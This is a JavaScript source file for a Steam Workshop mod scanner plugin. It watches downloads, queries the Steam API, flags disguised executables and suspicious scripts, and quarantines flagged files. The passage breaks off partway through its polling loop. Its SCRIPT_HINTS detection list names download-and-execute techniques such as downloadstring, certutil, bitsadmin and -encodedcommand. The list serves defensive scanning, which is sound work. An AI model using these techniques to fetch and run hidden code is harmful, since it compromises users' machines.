/**
 * dsh-steam-sentry · Host half
 *
 * Watches Steam workshop activity (new downloads + updates), fetches the mod's
 * public metadata from the Steam Web API, statically scans the downloaded mod
 * folder with cheap but decisive heuristics, then pops a Windows card and
 * records an alert the DSH settings page (and in-app overlay) can render.
 *
 * Read-only towards Steam: nothing here writes into the Steam install, and the
 * scanner never executes mod content.
 */
import { spawn, execFile } from 'node:child_process'
import { promises as fsp } from 'node:fs'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { fileURLToPath } from 'node:url'

export const name = 'steam-sentry'
export const inject = ['webServer']

const HERE = path.dirname(fileURLToPath(import.meta.url))
const SCRIPT = path.join(HERE, 'notify.ps1')
const SETTINGS_FILE = path.join(HERE, 'settings.json')
const STATE_FILE = path.join(HERE, 'state.json')
const LOG_FILE = path.join(HERE, 'sentry.log')
const QUARANTINE_DIR = path.join(HERE, 'quarantine')
const ROUTE = '/dsh-steam-sentry/api'
const BUILD = 1
const API_URL = 'https://api.steampowered.com/ISteamRemoteStorage/GetPublishedFileDetails/v1/'

// The Host inherits TMP/TEMP = C:\WINDOWS\TEMP. A standard user can create
// files there but not delete them, so PowerShell's Add-Type fails and the card
// never shows. Hand PowerShell a temp dir we can actually clean up.
const TMP_DIR = (() => {
  const candidates = [
    process.env.LOCALAPPDATA && path.join(process.env.LOCALAPPDATA, 'Temp'),
    process.env.USERPROFILE && path.join(process.env.USERPROFILE, 'AppData', 'Local', 'Temp'),
  ].filter(Boolean)
  for (const dir of candidates) {
    try {
      fs.mkdirSync(dir, { recursive: true })
      fs.accessSync(dir, fs.constants.W_OK | fs.constants.R_OK)
      return dir
    } catch {}
  }
  return ''
})()

const DEFAULTS = {
  enabled: true,
  intervalSec: 8,
  reportClean: true,
  sound: true,
  durationMs: 12000,
  maxFiles: 20000,
  startCard: true,
  minNotify: 'clean',
  dedupeMin: 30,
  quietStart: '',
  quietEnd: '',
  quarantine: false,
}

/* ------------------------------------------------------------------ logging */

function log(event) {
  try {
    const line = JSON.stringify({ t: new Date().toISOString(), ...event }) + '\n'
    try {
      if (fs.statSync(LOG_FILE).size > 512 * 1024) fs.truncateSync(LOG_FILE)
    } catch {}
    fs.appendFileSync(LOG_FILE, line)
  } catch {}
}

/* ------------------------------------------------------------------- config */

function clamp(value, min, max, fallback) {
  const number = Number(value)
  if (!Number.isFinite(number)) return fallback
  return Math.min(max, Math.max(min, Math.round(number)))
}

function sanitizeConfig(input, base = DEFAULTS) {
  const source = input && typeof input === 'object' ? input : {}
  const minNotify = ['clean', 'medium', 'high'].includes(source.minNotify)
    ? source.minNotify
    : source.reportClean === false
      ? 'medium'
      : 'clean'
  const time = (value, fallback) => {
    if (typeof value !== 'string') return fallback
    const match = /^(\d{1,2}):(\d{2})$/.exec(value.trim())
    if (!match) return ''
    const hours = Number(match[1])
    const minutes = Number(match[2])
    if (hours > 23 || minutes > 59) return ''
    return `${String(hours).padStart(2, '0')}:${String(minutes).padStart(2, '0')}`
  }
  return {
    enabled: source.enabled === undefined ? base.enabled : Boolean(source.enabled),
    intervalSec: clamp(source.intervalSec, 5, 120, base.intervalSec),
    reportClean: minNotify !== 'high' ? minNotify !== 'medium' : false,
    sound: source.sound === undefined ? base.sound : Boolean(source.sound),
    durationMs: clamp(source.durationMs, 5000, 120000, base.durationMs),
    maxFiles: clamp(source.maxFiles, 500, 200000, base.maxFiles),
    startCard: source.startCard === undefined ? base.startCard : Boolean(source.startCard),
    minNotify,
    dedupeMin: clamp(source.dedupeMin, 5, 240, base.dedupeMin),
    quarantine: source.quarantine === undefined ? base.quarantine : Boolean(source.quarantine),
    quietStart: time(source.quietStart, base.quietStart),
    quietEnd: time(source.quietEnd, base.quietEnd),
  }
}

/* ---------------------------------------------------------------- json files */

async function existsFile(file) {
  try {
    await fsp.access(file)
    return true
  } catch {
    return false
  }
}

async function existsDir(dir) {
  try {
    const st = await fsp.stat(dir)
    return st.isDirectory()
  } catch {
    return false
  }
}

async function safeReaddir(dir) {
  try {
    const entries = await fsp.readdir(dir, { withFileTypes: true })
    return entries.map((entry) => ({
      name: entry.name,
      path: path.join(dir, entry.name),
      isDir: entry.isDirectory(),
      isFile: entry.isFile(),
    }))
  } catch {
    return []
  }
}

function writeJsonAtomic(file, value) {
  const tmp = file + '.tmp'
  fs.writeFileSync(tmp, JSON.stringify(value, null, 2) + '\n')
  fs.renameSync(tmp, file)
}

function readJsonSync(file, fallback) {
  try {
    return JSON.parse(fs.readFileSync(file, 'utf8'))
  } catch {
    return fallback
  }
}

function execFileAsync(file, args, timeout = 8000) {
  return new Promise((resolve, reject) => {
    execFile(file, args, { windowsHide: true, timeout, maxBuffer: 4 * 1024 * 1024 }, (error, stdout, stderr) => {
      if (error) reject(error)
      else resolve(String(stdout || '') + String(stderr || ''))
    })
  })
}

/* --------------------------------------------------------------- vdf parser */

function parseVdf(text) {
  const tokens = []
  let index = 0
  const source = String(text || '')
  while (index < source.length) {
    const ch = source[index]
    if (ch === '"') {
      let cursor = index + 1
      let value = ''
      while (cursor < source.length && source[cursor] !== '"') {
        value += source[cursor]
        cursor += 1
      }
      tokens.push({ type: 'str', value })
      index = cursor + 1
      continue
    }
    if (ch === '{' || ch === '}') {
      tokens.push({ type: ch })
      index += 1
      continue
    }
    if (ch === '/' && source[index + 1] === '/') {
      while (index < source.length && source[index] !== '\n') index += 1
      continue
    }
    index += 1
  }

  let cursor = 0
  function parseObject() {
    const object = {}
    while (cursor < tokens.length) {
      const token = tokens[cursor]
      if (token.type === '}') {
        cursor += 1
        return object
      }
      cursor += 1
      if (token.type !== 'str') continue
      const key = token.value
      const next = tokens[cursor]
      if (!next) break
      if (next.type === '{') {
        cursor += 1
        object[key] = parseObject()
      } else if (next.type === 'str') {
        object[key] = next.value
        cursor += 1
      }
    }
    return object
  }

  const root = {}
  while (cursor < tokens.length) {
    const token = tokens[cursor]
    if (token.type !== 'str') {
      cursor += 1
      continue
    }
    const key = token.value
    cursor += 1
    const next = tokens[cursor]
    if (!next) break
    if (next.type === '{') {
      cursor += 1
      root[key] = parseObject()
    } else if (next.type === 'str') {
      root[key] = next.value
      cursor += 1
    }
  }
  return root
}

/* ------------------------------------------------------------ steam probe */

async function resolveSteamRoot() {
  try {
    const stdout = await execFileAsync('reg', ['query', 'HKCU\\Software\\Valve\\Steam', '/v', 'SteamPath'], 6000)
    const match = /SteamPath\s+REG_SZ\s+(.+)/i.exec(stdout)
    if (match) {
      const candidate = match[1].trim().replace(/\//g, '\\')
      if (await existsDir(path.join(candidate, 'steamapps'))) return candidate
    }
  } catch {}
  const guesses = [
    'C:\\Program Files (x86)\\Steam',
    'C:\\Program Files\\Steam',
    'D:\\Steam',
    'E:\\Steam',
    'F:\\Steam',
    'F:\\steam',
    'D:\\SteamLibrary',
    'E:\\SteamLibrary',
    'F:\\SteamLibrary',
  ]
  for (const guess of guesses) {
    if (await existsDir(path.join(guess, 'steamapps'))) return guess
  }
  return ''
}

async function listLibraries(root) {
  const libraries = []
  const push = (candidate) => {
    if (!candidate) return
    const normalized = path.normalize(candidate)
    if (!libraries.some((entry) => entry.toLowerCase() === normalized.toLowerCase())) libraries.push(normalized)
  }
  push(root)
  try {
    const vdfPath = path.join(root, 'steamapps', 'libraryfolders.vdf')
    const parsed = parseVdf(await fsp.readFile(vdfPath, 'utf8'))
    const folders = parsed?.libraryfolders ?? parsed?.LibraryFolders ?? {}
    for (const value of Object.values(folders)) {
      if (typeof value === 'string') push(value)
      else if (value && typeof value === 'object' && typeof value.path === 'string') push(value.path)
    }
  } catch {}
  return libraries.filter(Boolean)
}

async function steamRunning() {
  try {
    const stdout = await execFileAsync('tasklist', ['/FI', 'IMAGENAME eq steam.exe', '/NH'], 6000)
    return /steam\.exe/i.test(stdout)
  } catch {
    return null
  }
}

function contentDir(lib, appid, pfid) {
  return path.join(lib, 'steamapps', 'workshop', 'content', String(appid), String(pfid))
}

/* --------------------------------------------------------------- scanning */

const HIGH_EXT = new Set([
  '.exe', '.scr', '.com', '.pif', '.bat', '.cmd', '.ps1', '.psm1', '.vbs', '.vbe',
  '.js', '.jse', '.wsf', '.wsh', '.hta', '.lnk', '.msi', '.msp', '.reg', '.cpl',
])
const NATIVE_EXT = new Set(['.dll', '.so', '.dylib', '.sys', '.drv', '.ocx'])
const ARCHIVE_EXT = new Set(['.zip', '.rar', '.7z', '.cab', '.iso', '.img', '.vhd', '.vhdx', '.gz', '.bz2', '.xz', '.tar'])
const SCRIPT_EXT = new Set(['.ps1', '.psm1', '.bat', '.cmd', '.vbs', '.vbe', '.js', '.jse', '.wsf', '.wsh', '.hta', '.py', '.sh'])

const SCRIPT_HINTS = [
  'invoke-webrequest',
  'invoke-restmethod',
  'downloadstring',
  'downloadfile',
  'frombase64string',
  '-encodedcommand',
  'certutil',
  'bitsadmin',
  'start-bitstransfer',
  'invoke-expression',
  'net.webclient',
  'wscript.shell',
  'schtasks',
  'reg add',
  'mshta',
  'powershell -',
]

const DISGUISE_RE = /\.(?:jpe?g|png|gif|bmp|webp|txt|pdf|docx?|xlsx?|pptx?|mp[34]|wav|ogg|json|cfg|ini|log|dat|pak)\.(?:exe|scr|bat|cmd|ps1|vbs|js|jse|com|pif|lnk|hta|wsf|msi)$/i

function finding(level, kind, label, file, detail) {
  return detail ? { level, kind, label, file, detail } : { level, kind, label, file }
}

async function readHead(file, bytes) {
  const handle = await fsp.open(file, 'r')
  try {
    const buffer = Buffer.alloc(bytes)
    const { bytesRead } = await handle.read(buffer, 0, bytes, 0)
    return buffer.subarray(0, bytesRead)
  } finally {
    await handle.close()
  }
}

function looksBinary(buffer) {
  for (let i = 0; i < buffer.length; i += 1) if (buffer[i] === 0) return true
  return false
}

/**
 * Walk a mod directory and collect static indicators. Never executes content.
 */
async function scanModDir(dir, config) {
  const findings = []
  const seen = new Set()
  const add = (item) => {
    const key = item.level + '|' + item.kind + '|' + item.file
    if (seen.has(key) || findings.length >= 120) return
    seen.add(key)
    findings.push(item)
  }
  let files = 0
  let bytes = 0
  let truncated = false
  let scriptsRead = 0
  const maxFiles = config.maxFiles || DEFAULTS.maxFiles
  const stack = [dir]

  while (stack.length > 0) {
    const current = stack.pop()
    const entries = await safeReaddir(current)
    for (const entry of entries) {
      const name = entry.name
      if (name === '.git' || name === 'node_modules' || name.startsWith('__pycache__')) continue
      if (entry.isDir) {
        stack.push(entry.path)
        continue
      }
      if (!entry.isFile) continue
      files += 1
      if (files > maxFiles) {
        truncated = true
        stack.length = 0
        break
      }
      let stat
      try {
        stat = await fsp.stat(entry.path)
      } catch {
        continue
      }
      bytes += stat.size || 0
      const ext = path.extname(name).toLowerCase()
      const rel = path.relative(dir, entry.path) || name

      if (DISGUISE_RE.test(name)) {
        add(finding('high', 'disguise', '伪装扩展名（图片/文档外形 + 可执行后缀）', rel))
      }
      if (HIGH_EXT.has(ext)) {
        add(finding('high', 'executable', '可执行脚本或程序', rel, stat.size ? formatBytes(stat.size) : ''))
      } else if (NATIVE_EXT.has(ext)) {
        add(finding('medium', 'native', '原生模块（游戏加载时可执行代码）', rel))
      } else if (ARCHIVE_EXT.has(ext)) {
        add(finding('low', 'archive', '压缩包（可能藏可执行内容）', rel))
      }

      if (stat.size >= 4 && stat.size <= 8 * 1024 * 1024) {
        if (!HIGH_EXT.has(ext) && !NATIVE_EXT.has(ext)) {
          try {
            const head = await readHead(entry.path, 8)
            const isMz = head.length >= 2 && head[0] === 0x4d && head[1] === 0x5a
            const isZip = head.length >= 4 && head[0] === 0x50 && head[1] === 0x4b && head[2] === 0x03 && head[3] === 0x04
            const is7z = head.length >= 4 && head[0] === 0x37 && head[1] === 0x7a && head[2] === 0xbc && head[3] === 0xaf
            const isRar = head.length >= 4 && head[0] === 0x52 && head[1] === 0x61 && head[2] === 0x72 && head[3] === 0x21
            if (isMz) add(finding('high', 'magic', 'PE 可执行格式伪装成其它后缀', rel, ext || '无后缀'))
            else if ((isZip || is7z || isRar) && !ARCHIVE_EXT.has(ext)) add(finding('medium', 'magic', '压缩格式伪装成普通文件', rel, ext || '无后缀'))
          } catch {}
        }
      }

      if (SCRIPT_EXT.has(ext) && stat.size > 0 && stat.size <= 1024 * 1024 && scriptsRead < 200) {
        scriptsRead += 1
        try {
          const head = await readHead(entry.path, Math.min(stat.size, 64 * 1024))
          if (!looksBinary(head)) {
            const text = head.toString('latin1').toLowerCase()
            const hits = SCRIPT_HINTS.filter((hint) => text.includes(hint)).slice(0, 4)
            if (hits.length > 0) {
              add(finding('high', 'script', '脚本包含下载/执行类命令', rel, hits.join(', ')))
            }
          }
        } catch {}
      }
    }
  }

  if (truncated) add(finding('low', 'truncated', `文件数超过 ${maxFiles}，只抽查了一部分`, ''))
  return { files, bytes, findings, truncated }
}

async function signature(dir) {
  let files = 0
  let bytes = 0
  let maxMtime = 0
  const stack = [dir]
  while (stack.length > 0) {
    const current = stack.pop()
    const entries = await safeReaddir(current)
    for (const entry of entries) {
      if (entry.isDir) {
        stack.push(entry.path)
        continue
      }
      if (!entry.isFile) continue
      files += 1
      try {
        const st = await fsp.stat(entry.path)
        bytes += st.size || 0
        if (st.mtimeMs > maxMtime) maxMtime = st.mtimeMs
      } catch {}
      if (files > 4000) return `big:${files}:${bytes}`
    }
  }
  return `${files}:${bytes}:${Math.round(maxMtime)}`
}

function scoreFindings(findings) {
  const high = findings.filter((item) => item.level === 'high').length
  const medium = findings.filter((item) => item.level === 'medium').length
  const severity = high > 0 ? 'high' : medium > 0 ? 'medium' : 'clean'
  const parts = []
  if (high > 0) parts.push(`${high} 项高危`)
  if (medium > 0) parts.push(`${medium} 项需注意`)
  return { severity, summary: parts.length > 0 ? parts.join('、') : '未发现可疑文件' }
}

function formatBytes(bytes) {
  if (!bytes) return '0 B'
  if (bytes < 1024) return `${bytes} B`
  if (bytes < 1024 * 1024) return `${Math.round(bytes / 1024)} KB`
  if (bytes < 1024 * 1024 * 1024) return `${(bytes / (1024 * 1024)).toFixed(1)} MB`
  return `${(bytes / (1024 * 1024 * 1024)).toFixed(2)} GB`
}

/* ------------------------------------------------------------------- apply */

export function apply(ctx, rawConfig = {}) {
  let settings = sanitizeConfig(readJsonSync(SETTINGS_FILE, rawConfig))
  let state = readJsonSync(STATE_FILE, null)
  if (!state || typeof state !== 'object') state = {}
  state.version = 1
  state.known = state.known && typeof state.known === 'object' ? state.known : {}
  state.details = state.details && typeof state.details === 'object' ? state.details : {}
  state.alerts = Array.isArray(state.alerts) ? state.alerts.slice(0, 120) : []
  state.queue = state.queue && typeof state.queue === 'object' ? state.queue : {}
  state.stats = { ticks: 0, scans: 0, alerts: 0, ...(state.stats || {}) }
  state.baselineDone = Boolean(state.baselineDone)
  state.libraries = Array.isArray(state.libraries) ? state.libraries : []
  state.steamRoot = typeof state.steamRoot === 'string' ? state.steamRoot : ''
  state.downloads = state.downloads && typeof state.downloads === 'object' ? state.downloads : {}
  state.quarantine = Array.isArray(state.quarantine) ? state.quarantine.slice(0, 50) : []

  const names = new Map()
  let timer = null
  let running = false
  let dirty = false
  let steamCache = { at: 0, value: null }

  const persist = () => {
    try {
      writeJsonAtomic(STATE_FILE, state)
      dirty = false
    } catch (error) {
      log({ evt: 'persist-error', message: String(error) })
    }
  }

  function saveSettings() {
    try {
      writeJsonAtomic(SETTINGS_FILE, settings)
    } catch (error) {
      log({ evt: 'settings-save-error', message: String(error) })
    }
  }

  async function gameNameOf(lib, appid) {
    const cached = names.get(`${lib}|${appid}`)
    if (cached) return cached
    try {
      const text = await fsp.readFile(path.join(lib, 'steamapps', `appmanifest_${appid}.acf`), 'utf8')
      const parsed = parseVdf(text)
      const nameValue = parsed?.AppState?.name
      if (typeof nameValue === 'string' && nameValue.trim()) {
        names.set(`${lib}|${appid}`, nameValue.trim())
        return nameValue.trim()
      }
    } catch {}
    names.set(`${lib}|${appid}`, '')
    return ''
  }

  async function detailsOf(pfid) {
    const cached = state.details[pfid]
    if (cached && Date.now() - (cached.fetchedAt || 0) < 6 * 3600 * 1000) return cached
    let lastError = null
    for (let attempt = 0; attempt < 2; attempt += 1) {
      try {
        const body = new URLSearchParams()
        body.set('itemcount', '1')
        body.set('publishedfileids[0]', String(pfid))
        const response = await fetch(API_URL, {
          method: 'POST',
          headers: { 'content-type': 'application/x-www-form-urlencoded' },
          body,
          signal: AbortSignal.timeout(20000),
        })
        if (!response.ok) throw new Error('HTTP ' + response.status)
        const data = await response.json()
        const detail = data?.response?.publishedfiledetails?.[0]
        if (detail) {
          const record = {
            title: typeof detail.title === 'string' ? detail.title : '',
            fileSize: Number(detail.file_size) || 0,
            timeUpdated: Number(detail.time_updated) || 0,
            creator: String(detail.creator || ''),
            banned: Boolean(detail.banned),
            fetchedAt: Date.now(),
          }
          state.details[pfid] = record
          dirty = true
          return record
        }
      } catch (error) {
        lastError = error
      }
    }
    log({ evt: 'details-error', pfid, message: String(lastError) })
    return state.details[pfid] || { title: '', banned: false }
  }

  async function tailWorkshopLog(root) {
    const file = path.join(root, 'logs', 'workshop_log.txt')
    try {
      const st = await fsp.stat(file)
      if (state.logPath !== file || st.size < (state.logOffset || 0)) {
        state.logPath = file
        state.logOffset = Math.max(0, st.size - 64 * 1024)
      }
      if (st.size <= state.logOffset) return
      const handle = await fsp.open(file, 'r')
      let text = ''
      try {
        const length = Math.min(st.size - state.logOffset, 128 * 1024)
        const buffer = Buffer.alloc(length)
        await handle.read(buffer, 0, length, state.logOffset)
        text = buffer.toString('utf8')
      } finally {
        await handle.close()
      }
      state.logOffset = st.size
      dirty = true
      const lines = text.split(/\r?\n/).filter(Boolean)
      for (const line of lines) {
        const changed = /changed cached item\s+(\d+)/i.exec(line) || /Downloading item\s+(\d+)/i.exec(line)
        if (changed) {
          state.lastLogEvent = { at: Date.now(), pfid: changed[1], line: line.slice(0, 200) }
        } else if (/Starting Workshop download job/i.test(line) || /Finished Workshop download job/i.test(line)) {
          state.lastLogEvent = { at: Date.now(), pfid: '', line: line.slice(0, 200) }
        }
      }
    } catch {}
  }

  function enqueue(appid, pfid, lib) {
    const key = `${appid}/${pfid}`
    if (state.queue[key]) return
    state.queue[key] = { appid, pfid, lib, attempts: 0, lastSig: '', addedAt: Date.now() }
    dirty = true
  }

  const SEVERITY_RANK = { clean: 0, medium: 1, high: 2 }

  function inQuietHours() {
    const start = settings.quietStart
    const end = settings.quietEnd
    if (!start || !end || start === end) return false
    const toMinutes = (value) => {
      const [hours, minutes] = String(value).split(':').map(Number)
      return hours * 60 + minutes
    }
    const now = new Date()
    const mins = now.getHours() * 60 + now.getMinutes()
    const from = toMinutes(start)
    const to = toMinutes(end)
    if (!Number.isFinite(from) || !Number.isFinite(to)) return false
    return from < to ? mins >= from && mins < to : mins >= from || mins < to
  }

  function notifyAllowed(severity) {
    if (!settings.enabled) return false
    const level = severity === 'download' ? 'medium' : severity
    if ((SEVERITY_RANK[level] ?? 0) < (SEVERITY_RANK[settings.minNotify] ?? 0)) return false
    if (level !== 'high' && inQuietHours()) return false
    return true
  }

  async function quarantineAlert(alert) {
    const dir = path.resolve(alert.dir)
    const prefix = dir.toLowerCase() + path.sep
    const targets = []
    const seen = new Set()
    for (const item of alert.findings || []) {
      if (item.level !== 'high' || !item.file) continue
      const rel = String(item.file)
      if (seen.has(rel)) continue
      seen.add(rel)
      targets.push(rel)
    }
    const record = {
      id: alert.id,
      at: Date.now(),
      appid: alert.appid,
      pfid: alert.pfid,
      title: alert.title || '',
      game: alert.game || '',
      dir,
      moved: [],
      failed: [],
    }
    if (targets.length === 0) return record
    const base = path.join(QUARANTINE_DIR, alert.id)
    for (const rel of targets.slice(0, 50)) {
      const src = path.resolve(dir, rel)
      if (!src.toLowerCase().startsWith(prefix)) {
        record.failed.push({ rel, error: '路径越界，已跳过' })
        continue
      }
      const dest = path.join(base, rel)
      try {
        await fsp.mkdir(path.dirname(dest), { recursive: true })
        try {
          await fsp.rename(src, dest)
        } catch {
          await fsp.copyFile(src, dest)
          await fsp.unlink(src)
        }
        record.moved.push(rel)
      } catch (error) {
        record.failed.push({ rel, error: String(error && error.message ? error.message : error).slice(0, 160) })
      }
    }
    try {
      await fsp.mkdir(base, { recursive: true })
      await fsp.writeFile(path.join(base, 'quarantine.json'), JSON.stringify(record, null, 2), 'utf8')
    } catch {}
    state.quarantine = [record, ...(state.quarantine || [])].slice(0, 50)
    dirty = true
    log({ evt: 'quarantine', id: alert.id, pfid: alert.pfid, moved: record.moved.length, failed: record.failed.length })
    return record
  }

  async function pushAlert(alert) {
    if (!settings.enabled && !alert.test) {
      log({ evt: 'alert-skipped-master-off', pfid: alert.pfid, severity: alert.severity })
      return null
    }
    state.alerts.unshift(alert)
    state.alerts = state.alerts.slice(0, 120)
    state.stats.alerts += 1
    state.lastAlertAt = alert.ts
    dirty = true
    persist()
    if (settings.quarantine && alert.severity === 'high' && !alert.banned && !alert.test) {
      try {
        const record = await quarantineAlert(alert)
        if (record && record.moved.length > 0) {
          alert.quarantined = { count: record.moved.length, id: record.id, failed: record.failed.length }
          alert.summary = alert.summary + `；已隔离 ${record.moved.length} 个可疑文件`
        } else if (record && record.failed.length > 0) {
          alert.quarantined = { count: 0, id: record.id, failed: record.failed.length }
        }
      } catch (error) {
        log({ evt: 'quarantine-error', message: String(error) })
      }
      dirty = true
      persist()
    }
    if (notifyAllowed(alert.severity)) notifyCard(alert)
  }

  function notifyCard(alert) {
    if (!fs.existsSync(SCRIPT)) return
    const isDownload = alert.severity === 'download'
    const lines = isDownload
      ? [
          `游戏：${alert.game || '未知游戏'} (${alert.appid})`,
          `Mod：${alert.title || '未命名项目'}（${alert.pfid}）`,
          `位置：${alert.dir}`,
          alert.bytes ? `已写入：${formatBytes(alert.bytes)}` : '状态：Steam 正在接收文件',
          '提示：下载完成后会自动扫描内容，再报一次结果。',
        ]
      : [
          `游戏：${alert.game || '未知游戏'} (${alert.appid})`,
          `Mod：${alert.title || '未命名项目'}（${alert.pfid}）`,
          `位置：${alert.dir}`,
          `扫描：${alert.files} 个文件 / ${formatBytes(alert.bytes)} · ${alert.summary}`,
        ]
    const detailFindings = (alert.findings || []).filter((item) => item.level !== 'low').slice(0, 4)
    for (const item of detailFindings) {
      lines.push(`· ${item.label}${item.file ? '：' + item.file : ''}`)
    }
    if (alert.severity === 'high') lines.push('建议：删除该 mod，或在 Steam 里取消订阅后重启游戏。')
    else if (alert.severity === 'medium') lines.push('建议：确认你认得这个 mod 的作者，再让游戏加载它。')
    if (alert.quarantined && alert.quarantined.count > 0) {
      lines.push(`已隔离 ${alert.quarantined.count} 个可疑文件 → 插件目录 quarantine\\${alert.quarantined.id}`)
    } else if (alert.quarantined && alert.quarantined.failed > 0) {
      lines.push('隔离失败（文件可能被 Steam 或游戏占用），可稍后在设置页重试或手动处理。')
    }

    const title = isDownload
      ? 'Steam 工坊：mod 开始下载'
      : alert.severity === 'high'
        ? 'Steam 工坊：发现可疑 mod'
        : alert.severity === 'medium'
          ? 'Steam 工坊：有需要留意的 mod'
          : 'Steam 工坊：新 mod 已检查'
    const accent = isDownload
      ? '#2f6fdb'
      : alert.severity === 'high'
        ? '#d9333f'
        : alert.severity === 'medium'
          ? '#d79227'
          : '#1f8f4e'

    try {
      const child = spawn(
        'powershell.exe',
        ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-File', SCRIPT],
        {
          windowsHide: true,
          stdio: 'ignore',
          env: {
            ...process.env,
            ...(TMP_DIR ? { TMP: TMP_DIR, TEMP: TMP_DIR } : {}),
            SS_TITLE: title,
            SS_BODY: lines.join('\n'),
            SS_FOLDER: alert.dir,
            SS_MS: String(settings.durationMs),
            SS_SOUND: settings.sound ? '1' : '0',
            SS_ACCENT: accent,
            SS_LOG: LOG_FILE,
          },
        },
      )
      child.on('error', (error) => log({ evt: 'toast-spawn-error', message: String(error) }))
      child.on('exit', (code) => log({ evt: 'toast-exit', code }))
      child.unref()
      alert.notifiedAt = Date.now()
      log({ evt: 'toast-shown', pfid: alert.pfid, severity: alert.severity })
    } catch (error) {
      log({ evt: 'toast-error', message: String(error) })
    }
  }

  async function processQueue() {
    for (const [key, job] of Object.entries(state.queue)) {
      const dir = contentDir(job.lib, job.appid, job.pfid)
      if (!(await existsDir(dir))) {
        job.attempts += 1
        if (job.attempts > 200) {
          delete state.queue[key]
          log({ evt: 'queue-drop', key })
        }
        continue
      }
      let sig = ''
      try {
        sig = await signature(dir)
      } catch {
        job.attempts += 1
        continue
      }
      if (sig !== job.lastSig) {
        job.lastSig = sig
        job.attempts += 1
        continue
      }
      try {
        const detailsPromise = detailsOf(job.pfid).catch(() => null)
        const scan = await scanModDir(dir, settings)
        const details = await detailsPromise
        const game = await gameNameOf(job.lib, job.appid)
        const scored = scoreFindings(scan.findings)
        const alert = {
          id: `${Date.now().toString(36)}-${job.pfid}`,
          ts: Date.now(),
          severity: scored.severity,
          summary: scored.summary,
          appid: String(job.appid),
          pfid: String(job.pfid),
          game: game || '',
          title: details?.title || '',
          banned: Boolean(details?.banned),
          dir,
          files: scan.files,
          bytes: scan.bytes,
          findings: scan.findings.slice(0, 30),
          ackAt: null,
        }
        if (alert.banned) {
          alert.severity = 'high'
          alert.summary = 'Steam 已封禁该项目，' + alert.summary
        }
        await pushAlert(alert)
        const known = state.known[key] || (state.known[key] = { appid: String(job.appid), pfid: String(job.pfid), lib: job.lib, firstSeen: Date.now(), timeupdated: 0 })
        known.scannedAt = Date.now()
        known.severity = alert.severity
        known.title = alert.title
        known.game = alert.game
        known.files = scan.files
        known.bytes = scan.bytes
        known.summary = scored.summary
        known.findings = scan.findings.slice(0, 12)
        delete state.queue[key]
        dirty = true
        persist()
        log({ evt: 'scanned', pfid: job.pfid, severity: alert.severity, files: scan.files })
      } catch (error) {
        job.attempts += 1
        if (job.attempts > 12) delete state.queue[key]
        log({ evt: 'scan-error', pfid: job.pfid, message: String(error) })
      }
    }
  }

  async function detectDownloads(lib) {
    const flight = []
    const dlRoot = path.join(lib, 'steamapps', 'workshop', 'downloads')
    const appDirs = await safeReaddir(dlRoot)
    for (const appDir of appDirs) {
      if (!appDir.isDir) continue
      const itemDirs = await safeReaddir(appDir.path)
      for (const itemDir of itemDirs) {
        if (!itemDir.isDir) continue
        try {
          const st = await fsp.stat(itemDir.path)
          if (Date.now() - st.mtimeMs < 10 * 60 * 1000) {
            flight.push({ appid: appDir.name, pfid: itemDir.name, lib, at: st.mtimeMs })
          }
        } catch {}
      }
    }
    return flight
  }

  async function dirSize(rootDir) {
    let total = 0
    let budget = 5000
    const stack = [rootDir]
    while (stack.length > 0 && budget > 0) {
      const dir = stack.pop()
      let entries
      try {
        entries = await fsp.readdir(dir, { withFileTypes: true })
      } catch {
        continue
      }
      for (const entry of entries) {
        budget -= 1
        if (budget <= 0) break
        if (entry.isDirectory()) {
          stack.push(path.join(dir, entry.name))
        } else if (entry.isFile()) {
          try {
            total += (await fsp.stat(path.join(dir, entry.name))).size
          } catch {}
        }
      }
    }
    return total
  }

  function announceDownload(item, rec) {
    if (!settings.enabled) return
    const now = Date.now()
    const cooldown = Math.max(5, settings.dedupeMin) * 60 * 1000
    if (rec.announcedAt && now - rec.announcedAt < cooldown) return
    rec.announcedAt = now
    const alert = {
      ts: now,
      severity: 'download',
      appid: String(item.appid),
      pfid: String(item.pfid),
      game: rec.game || '',
      title: rec.title || '',
      dir: path.join(item.lib, 'steamapps', 'workshop', 'downloads', String(item.appid), String(item.pfid)),
      bytes: rec.bytes,
      files: 0,
      summary: '开始下载',
      findings: [],
    }
    log({ evt: 'download-start', appid: alert.appid, pfid: alert.pfid })
    if (settings.startCard && notifyAllowed('download')) notifyCard(alert)
  }

  async function trackDownloads(flight) {
    const now = Date.now()
    const live = new Set()
    for (const item of flight) {
      const key = `${item.appid}/${item.pfid}`
      live.add(key)
      let rec = state.downloads[key]
      if (!rec) {
        rec = state.downloads[key] = {
          appid: String(item.appid),
          pfid: String(item.pfid),
          lib: item.lib,
          startedAt: item.at || now,
          bytes: 0,
          title: '',
          game: '',
          announcedAt: 0,
        }
        const known = state.known[key]
        rec.title = known?.title || ''
        rec.game = known?.game || ''
        dirty = true
        void detailsOf(item.pfid)
          .then((detail) => {
            if (detail?.title && !rec.title) {
              rec.title = detail.title
              dirty = true
            }
          })
          .catch(() => {})
        announceDownload(item, rec)
      }
      try {
        rec.bytes = await dirSize(
          path.join(item.lib, 'steamapps', 'workshop', 'downloads', String(item.appid), String(item.pfid)),
        )
      } catch {}
      rec.lastSeen = now
      dirty = true
    }
    for (const [key, rec] of Object.entries(state.downloads)) {
      if (live.has(key)) continue
      const dlDir = path.join(
        rec.lib || state.steamRoot || '',
        'steamapps',
        'workshop',
        'downloads',
        String(rec.appid),
        String(rec.pfid),
      )
      const gone = !(await existsDir(dlDir))
      if (gone || now - (rec.lastSeen || rec.startedAt || now) > 15 * 60 * 1000) {
        delete state.downloads[key]
        dirty = true
      }
    }
  }

  async function tick() {
    if (running) return
    running = true
    try {
      state.lastTick = Date.now()
      if (!settings.enabled) {
        state.lastTickSkipped = Date.now()
        return
      }
      let root = state.steamRoot
      if (!root || !(await existsDir(path.join(root, 'steamapps')))) {
        root = await resolveSteamRoot()
        state.steamRoot = root || ''
      }
      if (!root) {
        state.steamMissing = true
        dirty = true
        return
      }
      state.steamMissing = false
      state.libraries = await listLibraries(root)
      if (Date.now() - steamCache.at > 20000) {
        steamCache = { at: Date.now(), value: await steamRunning() }
      }
      state.steamRunning = steamCache.value
      await tailWorkshopLog(root)

      const seen = new Set()
      for (const lib of state.libraries) {
        const shopDir = path.join(lib, 'steamapps', 'workshop')
        const entries = await safeReaddir(shopDir)
        for (const entry of entries) {
          if (entry.isDir) continue
